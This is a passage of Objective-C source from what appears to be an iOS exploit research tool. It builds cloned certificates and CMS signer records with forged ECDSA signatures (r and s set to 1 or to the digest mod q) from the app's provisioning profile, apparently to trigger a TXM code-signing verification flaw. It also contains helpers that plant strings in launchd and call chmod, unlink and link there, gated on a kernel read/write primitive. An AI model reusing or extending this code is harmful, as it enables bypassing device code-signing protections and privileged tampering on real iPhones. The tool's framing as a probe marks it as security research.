            KPDerReadSpan(b, total, [spkiCh[1] rangeValue].location, &bitSp)) {
            pubKeyBitStrContentLen = bitSp.contentLen;
            if (algSp.tag == 0x30) {
                NSMutableArray<NSValue *> *algCh = [NSMutableArray array];
                if (KPCollectChildSpans(b, total, algSp.contentOff, algSp.contentLen, algCh) && algCh.count >= 2) {
                    KPDerSpan cOidSp;
                    if (KPDerReadSpan(b, total, [algCh[1] rangeValue].location, &cOidSp) && cOidSp.tag == 0x06) {
                        curveOIDData = [NSData dataWithBytes:b + cOidSp.contentOff length:cOidSp.contentLen];
                    }
                }
            }
        }
    }

    static const uint8_t kEcSha1[]   = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x01 };
    static const uint8_t kEcSha224[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x01 };
    static const uint8_t kEcSha256[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kEcSha384[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x03 };
    static const uint8_t kEcSha512[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x04 };
    int hk = 0;
    if (saOIDData.length == sizeof(kEcSha1) && memcmp(saOIDData.bytes, kEcSha1, sizeof(kEcSha1)) == 0) hk = 1;
    else if (saOIDData.length == sizeof(kEcSha224) && memcmp(saOIDData.bytes, kEcSha224, sizeof(kEcSha224)) == 0) hk = 2;
    else if (saOIDData.length == sizeof(kEcSha256) && memcmp(saOIDData.bytes, kEcSha256, sizeof(kEcSha256)) == 0) hk = 3;
    else if (saOIDData.length == sizeof(kEcSha384) && memcmp(saOIDData.bytes, kEcSha384, sizeof(kEcSha384)) == 0) hk = 4;
    else if (saOIDData.length == sizeof(kEcSha512) && memcmp(saOIDData.bytes, kEcSha512, sizeof(kEcSha512)) == 0) hk = 5;

    static const uint8_t kP256Curve[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x03, 0x01, 0x07 };
    static const uint8_t kP384Curve[] = { 0x2b, 0x81, 0x04, 0x00, 0x22 };
    static const uint8_t kP521Curve[] = { 0x2b, 0x81, 0x04, 0x00, 0x23 };
    int ck = 0;
    if (curveOIDData.length == sizeof(kP256Curve) && memcmp(curveOIDData.bytes, kP256Curve, sizeof(kP256Curve)) == 0) ck = 1;
    else if (curveOIDData.length == sizeof(kP384Curve) && memcmp(curveOIDData.bytes, kP384Curve, sizeof(kP384Curve)) == 0) ck = 2;
    else if (curveOIDData.length == sizeof(kP521Curve) && memcmp(curveOIDData.bytes, kP521Curve, sizeof(kP521Curve)) == 0) ck = 3;
    else {
        size_t ptLen = pubKeyBitStrContentLen > 0 ? pubKeyBitStrContentLen - 1 : 0;
        if (ptLen == 65) ck = 1;
        else if (ptLen == 97) ck = 2;
        else if (ptLen == 133) ck = 3;
    }

    return @{
        @"tbs": [NSData dataWithBytes:b + tbsSp.tlvOff length:tbsSp.tlvLen],
        @"sigAlg": [NSData dataWithBytes:b + saSp.tlvOff length:saSp.tlvLen],
        @"issuer": [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen],
        @"serial": [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen],
        @"subject": [NSData dataWithBytes:b + subSp.tlvOff length:subSp.tlvLen],
        @"sigAlgOID": saOIDData ?: [NSData data],
        @"curveOID": curveOIDData ?: [NSData data],
        @"hk": @(hk),
        @"ck": @(ck),
    };
}

static BOOL KPXT4ComputeDigestForHashKind(int hashKind, NSData *data, uint8_t *digestOut, size_t *dlenOut) {
    const uint8_t *p = (const uint8_t *)data.bytes;
    CC_LONG n = (CC_LONG)data.length;
    if (hashKind == 1) { CC_SHA1(p, n, digestOut); *dlenOut = 20; return YES; }
    if (hashKind == 2) { CC_SHA224(p, n, digestOut); *dlenOut = 28; return YES; }
    if (hashKind == 3) { CC_SHA256(p, n, digestOut); *dlenOut = 32; return YES; }
    if (hashKind == 4) { CC_SHA384(p, n, digestOut); *dlenOut = 48; return YES; }
    if (hashKind == 5) { CC_SHA512(p, n, digestOut); *dlenOut = 64; return YES; }
    return NO;
}

static NSData *KPXT4CloneCertWithWindowSig(NSDictionary *ci, int issuerCurveKind, BOOL isTrig) {
    const uint8_t *q = NULL;
    size_t qlen = 0;
    if (issuerCurveKind == 1) { q = kXT4Q256; qlen = sizeof(kXT4Q256); }
    else if (issuerCurveKind == 2) { q = kXT4Q384; qlen = sizeof(kXT4Q384); }
    else if (issuerCurveKind == 3) { q = kXT4Q521; qlen = sizeof(kXT4Q521); }
    else return nil;
    int hk = [ci[@"hk"] intValue];
    if (!hk) return nil;

    NSData *intR = nil;
    if (isTrig) {
        uint8_t digest[64];
        size_t dlen = 0;
        if (!KPXT4ComputeDigestForHashKind(hk, ci[@"tbs"], digest, &dlen)) return nil;
        uint8_t zmod[66];
        memset(zmod, 0, sizeof(zmod));
        size_t takeLen = MIN(dlen, qlen);
        KPXT4DigestModQ(digest, takeLen, q, qlen, zmod);
        intR = KPXT4DerMakeBigInt(zmod, qlen);
    } else {
        uint8_t oneB = 1;
        intR = KPXT4DerMakeBigInt(&oneB, 1);
    }
    if (!intR) return nil;
    NSMutableData *rsBody = [NSMutableData dataWithData:intR];
    [rsBody appendData:intR];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rsBody.bytes, rsBody.length);

    NSMutableData *bitContent = [NSMutableData dataWithLength:sigSeq.length + 1];
    uint8_t *bc = (uint8_t *)bitContent.mutableBytes;
    bc[0] = 0; // 0 unused bits
    memcpy(bc + 1, sigSeq.bytes, sigSeq.length);
    NSData *newSigVal = KPDerMakeTLV(0x03, (const uint8_t *)bitContent.bytes, bitContent.length);

    NSMutableData *certBody = [NSMutableData dataWithData:ci[@"tbs"]];
    [certBody appendData:ci[@"sigAlg"]];
    [certBody appendData:newSigVal];
    return KPDerMakeTLV(0x30, (const uint8_t *)certBody.bytes, certBody.length);
}

// Finds signer cert index via SignerInfo.sid (IssuerAndSerialNumber) and extracts SignerInfo digest OID hex
static NSInteger KPXT4FindSignerIndex(NSData *cms, NSArray<NSData *> *certs, NSInteger *outSidTag, NSString **outInfo) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(cms, &root, &sd)) return 0;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return 0;
    NSInteger siIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        KPDerSpan sp;
        if (KPDerReadSpan(b, total, [sdCh[i] rangeValue].location, &sp) && sp.tag == 0x31) siIdx = (NSInteger)i;
    }
    if (siIdx < 0) return 0;
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, [sdCh[(NSUInteger)siIdx] rangeValue].location, &sisSp)) return 0;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count < 1) return 0;
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, [sisCh[0] rangeValue].location, &siSp) || siSp.tag != 0x30) return 0;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return 0;
    KPDerSpan sidSp;
    if (!KPDerReadSpan(b, total, [siCh[1] rangeValue].location, &sidSp)) return 0;
    if (outSidTag) *outSidTag = (NSInteger)sidSp.tag;

    NSString *sigAlgHex = @"(none)";
    if (siCh.count >= 5) {
        KPDerSpan sigAlgSp;
        if (KPDerReadSpan(b, total, [siCh[siCh.count >= 6 ? 4 : 4] rangeValue].location, &sigAlgSp)) {
            NSMutableArray<NSValue *> *saCh = [NSMutableArray array];
            if (KPCollectChildSpans(b, total, sigAlgSp.contentOff, sigAlgSp.contentLen, saCh) && saCh.count >= 1) {
                KPDerSpan oidSp;
                if (KPDerReadSpan(b, total, [saCh[0] rangeValue].location, &oidSp) && oidSp.tag == 0x06) {
                    sigAlgHex = KPXT4HexShort(b + oidSp.contentOff, oidSp.contentLen);
                }
            }
        }
    }
    if (outInfo) *outInfo = [NSString stringWithFormat:@"signerInfo.signatureAlgOID=%@", sigAlgHex];

    if (sidSp.tag == 0x30) {
        NSMutableArray<NSValue *> *sidCh = [NSMutableArray array];
        if (KPCollectChildSpans(b, total, sidSp.contentOff, sidSp.contentLen, sidCh) && sidCh.count >= 2) {
            KPDerSpan issSp, serSp;
            KPDerReadSpan(b, total, [sidCh[0] rangeValue].location, &issSp);
            KPDerReadSpan(b, total, [sidCh[1] rangeValue].location, &serSp);
            NSData *wantIss = [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen];
            NSData *wantSer = [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen];
            for (NSUInteger k = 0; k < certs.count; k++) {
                NSDictionary *ci = KPXT4ExtractCertDict(certs[k]);
                if (ci && [ci[@"issuer"] isEqualToData:wantIss] && [ci[@"serial"] isEqualToData:wantSer]) {
                    return (NSInteger)k;
                }
            }
        }
    }
    return 0;
}

#pragma mark v4 launchd link/unlink/chmod helpers (use ctx->bufBase slots only)

static BOOL KPXT4_LdChmod(KPXTLd *ctx, NSString *path, int mode, NSMutableString *ioReport) {
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm4.chmod_p")) return NO;
    uint64_t ca[2] = { paddr, (uint64_t)mode };
    uint64_t cr = 0;
    if (!KPRSessionCall(ctx->s, ctx->chmodFn, ca, 2, NULL, 0, 6000, &cr, ioReport, "txm4.chmod")) return NO;
    return KPRRetInt32(cr) == 0;
}

static BOOL KPXT4_LdUnlink(KPXTLd *ctx, NSString *path, NSMutableString *ioReport) {
    uint64_t uf = KPXT_LdFn(ctx, "unlink");
    if (!uf) return NO;
    uint64_t paddr = ctx->bufBase + 0x10000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, paddr, path.UTF8String, ioReport, "txm4.unlink_p")) return NO;
    uint64_t ua[1] = { paddr };
    uint64_t ur = 0;
    if (!KPRSessionCall(ctx->s, uf, ua, 1, NULL, 0, 6000, &ur, ioReport, "txm4.unlink")) return NO;
    return KPRRetInt32(ur) == 0;
}

static BOOL KPXT4_LdLink(KPXTLd *ctx, NSString *srcPath, NSString *dstPath, NSMutableString *ioReport) {
    uint64_t lf = KPXT_LdFn(ctx, "link");
    if (!lf) return NO;
    uint64_t pa = ctx->bufBase + 0x10000;
    uint64_t pb = ctx->bufBase + 0x11000;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pa, srcPath.UTF8String, ioReport, "txm4.link_a")) return NO;
    if (!KPRPlantString(ctx->s, ctx->setjmpFn, pb, dstPath.UTF8String, ioReport, "txm4.link_b")) return NO;
    uint64_t la[2] = { pa, pb };
    uint64_t lr = 0;
    if (!KPRSessionCall(ctx->s, lf, la, 2, NULL, 0, 6000, &lr, ioReport, "txm4.link")) return NO;
    return KPRRetInt32(lr) == 0;
}

#pragma mark v5 SignerInfo ECDSA variant builder (original digestAlgorithm kept -> messageDigest valid; matching ecdsa-with-SHA<digest>)

static BOOL KPXT4DigestKindForDigestOID(NSData *oidData, int *outHashKind, NSData **outSigAlgOID) {
    static const uint8_t kDSha1[]   = { 0x2b, 0x0e, 0x03, 0x02, 0x1a };
    static const uint8_t kDSha224[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x04 };
    static const uint8_t kDSha256[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01 };
    static const uint8_t kDSha384[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x02 };
    static const uint8_t kDSha512[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x03 };
    static const uint8_t kSEcSha1[]   = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x01 };
    static const uint8_t kSEcSha224[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x01 };
    static const uint8_t kSEcSha256[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x02 };
    static const uint8_t kSEcSha384[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x03 };
    static const uint8_t kSEcSha512[] = { 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x04, 0x03, 0x04 };

    const uint8_t *p = (const uint8_t *)oidData.bytes;
    size_t n = oidData.length;
    if (n == sizeof(kDSha1) && memcmp(p, kDSha1, n) == 0) {
        *outHashKind = 1; *outSigAlgOID = [NSData dataWithBytes:kSEcSha1 length:sizeof(kSEcSha1)]; return YES;
    }
    if (n == sizeof(kDSha224) && memcmp(p, kDSha224, n) == 0) {
        *outHashKind = 2; *outSigAlgOID = [NSData dataWithBytes:kSEcSha224 length:sizeof(kSEcSha224)]; return YES;
    }
    if (n == sizeof(kDSha256) && memcmp(p, kDSha256, n) == 0) {
        *outHashKind = 3; *outSigAlgOID = [NSData dataWithBytes:kSEcSha256 length:sizeof(kSEcSha256)]; return YES;
    }
    if (n == sizeof(kDSha384) && memcmp(p, kDSha384, n) == 0) {
        *outHashKind = 4; *outSigAlgOID = [NSData dataWithBytes:kSEcSha384 length:sizeof(kSEcSha384)]; return YES;
    }
    if (n == sizeof(kDSha512) && memcmp(p, kDSha512, n) == 0) {
        *outHashKind = 5; *outSigAlgOID = [NSData dataWithBytes:kSEcSha512 length:sizeof(kSEcSha512)]; return YES;
    }
    return NO;
}

static NSData *KPXT4BuildSIVariantCMS(NSData *origCMS, NSData *signerCertDER, BOOL isTrig) {
    NSDictionary *scd = KPXT4ExtractCertDict(signerCertDER);
    if (!scd) return nil;
    NSData *eContent = nil;
    NSMutableArray<NSData *> *origG = nil;
    if (!KPXTExtractGenuineCertsAndUUID(origCMS, &origG, nil, &eContent) || !eContent.length) return nil;

    const uint8_t *b = (const uint8_t *)origCMS.bytes;
    size_t total = origCMS.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(origCMS, &root, &sd)) return nil;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return nil;

    // Find signerInfos SET (0x31): distinguish from digestAlgorithms SET by SignerInfo SEQ starting with INTEGER version (0x02)
    NSInteger siIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, [sdCh[i] rangeValue].location, &sp) || sp.tag != 0x31) continue;
        NSMutableArray<NSValue *> *ch = [NSMutableArray array];
        if (!KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, ch) || ch.count == 0) continue;
        KPDerSpan ch0;
        if (!KPDerReadSpan(b, total, [ch[0] rangeValue].location, &ch0) || ch0.tag != 0x30) continue;
        NSMutableArray<NSValue *> *ch0c = [NSMutableArray array];
        if (!KPCollectChildSpans(b, total, ch0.contentOff, ch0.contentLen, ch0c) || ch0c.count == 0) continue;
        KPDerSpan ch00;
        if (!KPDerReadSpan(b, total, [ch0c[0] rangeValue].location, &ch00) || ch00.tag != 0x02) continue;
        siIdx = (NSInteger)i;
    }
    if (siIdx < 0) return nil;

    NSRange sisR = [sdCh[(NSUInteger)siIdx] rangeValue];
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, sisR.location, &sisSp)) return nil;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count == 0) return nil;
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, [sisCh[0] rangeValue].location, &siSp) || siSp.tag != 0x30) return nil;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return nil;
    KPDerSpan digSp;
    if (!KPDerReadSpan(b, total, [siCh[2] rangeValue].location, &digSp) || digSp.tag != 0x30) return nil;
    NSMutableArray<NSValue *> *digCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, digSp.contentOff, digSp.contentLen, digCh) || digCh.count == 0) return nil;
    KPDerSpan digOidSp;
    if (!KPDerReadSpan(b, total, [digCh[0] rangeValue].location, &digOidSp) || digOidSp.tag != 0x06) return nil;
    NSData *digOIDData = [NSData dataWithBytes:b + digOidSp.contentOff length:digOidSp.contentLen];
    NSData *origDigAlgTLV = [NSData dataWithBytes:b + digSp.tlvOff length:digSp.tlvLen];

    int hashKind = 0;
    NSData *sigAlgOIDBytes = nil;
    if (!KPXT4DigestKindForDigestOID(digOIDData, &hashKind, &sigAlgOIDBytes)) return nil;

    NSData *sigAlgOidTLV = KPDerMakeTLV(0x06, (const uint8_t *)sigAlgOIDBytes.bytes, sigAlgOIDBytes.length);
    NSData *sigAlgTLV = KPDerMakeTLV(0x30, (const uint8_t *)sigAlgOidTLV.bytes, sigAlgOidTLV.length);

    NSRange r3 = [siCh[3] rangeValue];
    KPDerSpan sp3;
    if (!KPDerReadSpan(b, total, r3.location, &sp3)) return nil;
    NSData *signedAttrsTLV = nil;
    NSData *toHash = eContent;
    if (sp3.tag == 0xa0) {
        signedAttrsTLV = [NSData dataWithBytes:b + sp3.tlvOff length:sp3.tlvLen];
        toHash = KPDerMakeTLV(0x31, b + sp3.contentOff, sp3.contentLen);
    }

    NSData *intR = nil;
    if (isTrig) {
        uint8_t digest[64];
        size_t dlen = 0;
        if (!KPXT4ComputeDigestForHashKind(hashKind, toHash, digest, &dlen)) return nil;
        size_t takeLen = MIN(dlen, (size_t)32); // FIPS 186: leftmost min(hashBits, orderBits)
        uint8_t zmod[32];
        KPXT4DigestModQ(digest, takeLen, kXT4Q256, sizeof(kXT4Q256), zmod);
        intR = KPXT4DerMakeBigInt(zmod, 32);
    } else {
        uint8_t oneB = 1;
        intR = KPXT4DerMakeBigInt(&oneB, 1);
    }
    if (!intR) return nil;
    NSMutableData *rs = [NSMutableData dataWithData:intR];
    [rs appendData:intR];
    NSData *sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rs.bytes, rs.length);
    NSData *sigOctet = KPDerMakeTLV(0x04, (const uint8_t *)sigSeq.bytes, sigSeq.length);

    NSData *issTLV = scd[@"issuer"];
    NSData *serTLV = scd[@"serial"];
    NSMutableData *sidBody = [NSMutableData dataWithData:issTLV];
    [sidBody appendData:serTLV];
    NSData *newSID = KPDerMakeTLV(0x30, (const uint8_t *)sidBody.bytes, sidBody.length);

    static const uint8_t kVer1Bytes[] = { 0x02, 0x01, 0x01 };
    NSMutableData *siBody = [NSMutableData data];
    [siBody appendBytes:kVer1Bytes length:sizeof(kVer1Bytes)];
    [siBody appendData:newSID];
    [siBody appendData:origDigAlgTLV]; // original digestAlgorithm unchanged -> signedAttrs messageDigest still matches eContent
    if (signedAttrsTLV) [siBody appendData:signedAttrsTLV];
    [siBody appendData:sigAlgTLV];    // matching ecdsa-with-SHA<same digest>
    [siBody appendData:sigOctet];
    NSData *newSI = KPDerMakeTLV(0x30, (const uint8_t *)siBody.bytes, siBody.length);
    NSData *newSignerInfos = KPDerMakeTLV(0x31, (const uint8_t *)newSI.bytes, newSI.length);

    NSMutableArray<NSData *> *certList = [NSMutableArray array];
    [certList addObject:signerCertDER];
    [certList addObjectsFromArray:origG];
    NSMutableData *certsBody = [NSMutableData data];
    for (NSData *c in certList) [certsBody appendData:c];
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableData *sdBody = [NSMutableData data];
    BOOL replacedCerts = NO;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !replacedCerts) {
            [sdBody appendData:certsA0];
            replacedCerts = YES;
        } else if ((NSInteger)i == siIdx) {
            [sdBody appendData:newSignerInfos];
        } else {
            [sdBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!replacedCerts) return nil;
    NSData *newSD = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);
    NSData *newA0 = KPDerMakeTLV(0xa0, (const uint8_t *)newSD.bytes, newSD.length);

    NSMutableArray<NSValue *> *rootCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, rootCh)) return nil;
    NSMutableData *ciBody = [NSMutableData data];
    BOOL ciReplaced = NO;
    for (NSValue *v in rootCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !ciReplaced) {
            [ciBody appendData:newA0];
            ciReplaced = YES;
        } else {
            [ciBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!ciReplaced) [ciBody appendData:newA0];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

#pragma mark v4 sequential TXM executor module

@interface KPTXMWindowBugModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@property (nonatomic, assign) BOOL excludedFromRunAll;
@property (nonatomic, assign, readwrite) BOOL lastRunPassed;
@property (nonatomic, copy, readwrite) NSString *statusSummary;
@end

@implementation KPTXMWindowBugModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"root.txm.window_l4_oob";
        _title = @"TXM X509 Chain L<4 Check v4";
        _subtitle = @"24A446 TXM window L=1 via VerifyCertificateChain on X509 chain clone (unchanged TBS/SignerInfo) spawned by launchd from executable path after ret=0 preflight.";
        _icon = @"exclamationmark.shield.fill";
        _section = KPTestSectionRoot;
        _excludedFromRunAll = YES;
        _lastRunPassed = NO;
        _statusSummary = @"Not run (v4 preflight + X509 chain pairs)";
    }
    return self;
}

- (NSString *)runReport {
    self.lastRunPassed = NO;
    self.statusSummary = @"Running v4";
    NSMutableString *report = [NSMutableString stringWithString:@"=== KexProofV6 · TXM Bit-Reader L<4 Chain+SI Probe (v4.1) txm4-v1 ===\n"];

    NSString *docsDir = KPXT4DocumentsDir();
    NSString *stagePath = [docsDir stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSString *tracePath = KPXT4TracePath();
    NSString *bootPath = [docsDir stringByAppendingPathComponent:@"txm_boottime.bin"];

    struct timeval btNow = {0};
    size_t btLen = sizeof(btNow);
    sysctlbyname("kern.boottime", &btNow, &btLen, NULL, 0);

    NSData *prevStage = [NSData dataWithContentsOfFile:stagePath];
    NSString *prevStageStr = prevStage ? ([[NSString alloc] initWithData:prevStage encoding:NSUTF8StringEncoding] ?: @"") : @"";
    prevStageStr = [prevStageStr stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    NSData *prevBtData = [NSData dataWithContentsOfFile:bootPath];
    BOOL bootChanged = NO;
    if (prevBtData.length == sizeof(struct timeval)) {
        struct timeval prevBt = {0};
        memcpy(&prevBt, prevBtData.bytes, sizeof(prevBt));
        bootChanged = (prevBt.tv_sec != btNow.tv_sec) || (prevBt.tv_usec != btNow.tv_usec);
        [report appendFormat:@"Boottime check: prev=%lld.%06d now=%lld.%06d changed=%d\n",
         (long long)prevBt.tv_sec, (int)prevBt.tv_usec, (long long)btNow.tv_sec, (int)btNow.tv_usec, bootChanged];
    } else {
        [report appendFormat:@"Boottime check: no previous boottime stored.\n"];
    }
    KPXT4WriteSmallSync(bootPath, [NSData dataWithBytes:&btNow length:sizeof(btNow)]);
    KPXT4FsyncDir(docsDir);

    if (prevStageStr.length) {
        [report appendFormat:@"Previous stage file:\n%@\n", prevStageStr];
    }
    NSString *prevTrace = [NSString stringWithContentsOfFile:tracePath encoding:NSUTF8StringEncoding error:nil];
    if (prevTrace.length) {
        NSArray<NSString *> *lines = [prevTrace componentsSeparatedByString:@"\n"];
        NSUInteger start = lines.count > 70 ? lines.count - 70 : 0;
        NSMutableArray<NSString *> *tail = [NSMutableArray array];
        for (NSUInteger i = start; i < lines.count; i++) {
            if (lines[i].length) [tail addObject:lines[i]];
        }
        [report appendFormat:@"=== PREVIOUS RUN TRACE TAIL (%lu lines) ===\n%@\n",
         (unsigned long)tail.count, [tail componentsJoinedByString:@"\n"]];
        NSString *prevSave = [docsDir stringByAppendingPathComponent:@"txm_bug_trace_prev.log"];
        [[NSFileManager defaultManager] removeItemAtPath:prevSave error:nil];
        [[NSFileManager defaultManager] moveItemAtPath:tracePath toPath:prevSave error:nil];
    }
    KPXT4FsyncDir(docsDir);

    NSString *machine = KPXT4SysctlStr("hw.machine");
    NSString *build = KPXT4SysctlStr("kern.osversion");
    KPXT4Out(report, @"Device: %@ / %@ | pid=%d uid=%d euid=%d krwReady=%d bootChanged=%d prevStage=%@",
             machine, build, getpid(), getuid(), geteuid(), krw_is_ready(), bootChanged,
             prevStageStr.length ? prevStageStr : @"(none)");

    if (!krw_is_ready()) {
                KPXT4Out(report, @"VERDICT: KRW_NOT_READY (tap KRW (Terminus) first)");
        self.statusSummary = @"KRW not ready";
        return report;
    }

    NSString *bundlePath = NSBundle.mainBundle.bundlePath;
    NSString *provPath = [bundlePath stringByAppendingPathComponent:@"embedded.mobileprovision"];
    NSData *origCMS = [NSData dataWithContentsOfFile:provPath];
    if (!origCMS.length) {
        NSString *alt = [NSBundle.mainBundle pathForResource:@"embedded" ofType:@"mobileprovision"];
        if (alt) origCMS = [NSData dataWithContentsOfFile:alt];
    }
    NSMutableArray<NSData *> *genuineCerts = nil;
    NSString *uuidStr = nil;
    NSData *eContent = nil;
    BOOL parsedCMS = origCMS.length ? KPXTExtractGenuineCertsAndUUID(origCMS, &genuineCerts, &uuidStr, &eContent) : NO;
    KPXT4Out(report, @"Orig profile: len=%lu parsedCMS=%d genuineCerts=%lu uuid=%@ eContentLen=%lu",
             (unsigned long)origCMS.length, parsedCMS, (unsigned long)genuineCerts.count,
             uuidStr ?: @"(nil)", (unsigned long)eContent.length);
    if (!parsedCMS || genuineCerts.count == 0) {
        KPXT4Out(report, @"VERDICT: CMS_PARSE_FAIL");
        KPXT4SetDurableStage(@"failed_cms_parse_v4");
        return report;
    }

    NSString *srcExecPath = NSBundle.mainBundle.executablePath;
    NSString *srcInfoPath = [bundlePath stringByAppendingPathComponent:@"Info.plist"];
    NSData *infoData = [NSData dataWithContentsOfFile:srcInfoPath];
    NSString *execName = srcExecPath.lastPathComponent;
    NSUInteger srcExecSize = [[[NSFileManager defaultManager] attributesOfItemAtPath:srcExecPath error:nil][NSFileSize] unsignedLongValue];
    KPXT4Out(report, @"Bundle source: exec=%@ size=%lu infoPlist=%lu", execName, (unsigned long)srcExecSize, (unsigned long)infoData.length);
    if (!srcExecPath.length || !srcExecSize || !infoData.length || !execName.length) {
        KPXT4Out(report, @"VERDICT: BUNDLE_SRC_INVALID");
        return report;
    }

    // Extract cert metadata & log (NSDictionary storage — fully ARC-managed)
    NSMutableArray<NSDictionary *> *certDicts = [NSMutableArray array];
    for (NSUInteger i = 0; i < genuineCerts.count; i++) {
        NSDictionary *cd = KPXT4ExtractCertDict(genuineCerts[i]);
        if (!cd) cd = @{ @"hk": @(0), @"ck": @(0), @"tbs": [NSData data], @"sigAlg": [NSData data],
                         @"issuer": [NSData data], @"serial": [NSData data], @"subject": [NSData data],
                         @"sigAlgOID": [NSData data], @"curveOID": [NSData data] };
        [certDicts addObject:cd];
        unsigned char h[32];
        CC_SHA256(genuineCerts[i].bytes, (CC_LONG)genuineCerts[i].length, h);
        NSData *saOid = cd[@"sigAlgOID"];
        NSData *cvOid = cd[@"curveOID"];
        KPXT4Out(report, @"  cert[%lu] len=%lu sha8=%@ sigAlgOID=%@ curveOID=%@ hk=%d ck=%d iss==subj=%d",
                 (unsigned long)i, (unsigned long)genuineCerts[i].length, KPXT4HexShort(h, 8),
                 KPXT4DataShortHex(saOid, 16), KPXT4DataShortHex(cvOid, 12),
                 [cd[@"hk"] intValue], [cd[@"ck"] intValue], [cd[@"issuer"] isEqualToData:cd[@"subject"]]);
    }

    NSInteger sidTag = 0;
    NSString *siInfo = nil;
    NSInteger signerIdx = KPXT4FindSignerIndex(origCMS, genuineCerts, &sidTag, &siInfo);
    KPXT4Out(report, @"CMS SignerInfo: signerIdx=%ld sidTag=0x%lx %@ (all genuine certs count=%lu, byte-identical CMS SignerInfo/eContent preserved in all variants)",
             (long)signerIdx, (long)sidTag, siInfo ?: @"", (unsigned long)genuineCerts.count);

    // Build chain-edge pairs (i signed by j: issuer[i] == subject[j]) preferring non-signer i first.
    NSMutableArray<NSArray<NSNumber *> *> *pairs = [NSMutableArray array];
    for (int pass = 0; pass < 2; pass++) {
        for (NSUInteger i = 0; i < genuineCerts.count; i++) {
            if ((pass == 0) == (i == (NSUInteger)signerIdx)) continue;
            NSDictionary *cdI = certDicts[i];
            if ([cdI[@"hk"] intValue] == 0) continue;
            for (NSUInteger j = 0; j < genuineCerts.count; j++) {
                if (i == j) continue;
                NSDictionary *cdJ = certDicts[j];
                if ([cdJ[@"ck"] intValue] == 0) continue;
                if (![cdI[@"issuer"] isEqualToData:cdJ[@"subject"]]) continue;
                [pairs addObject:@[@(i), @(j)]];
            }
        }
    }
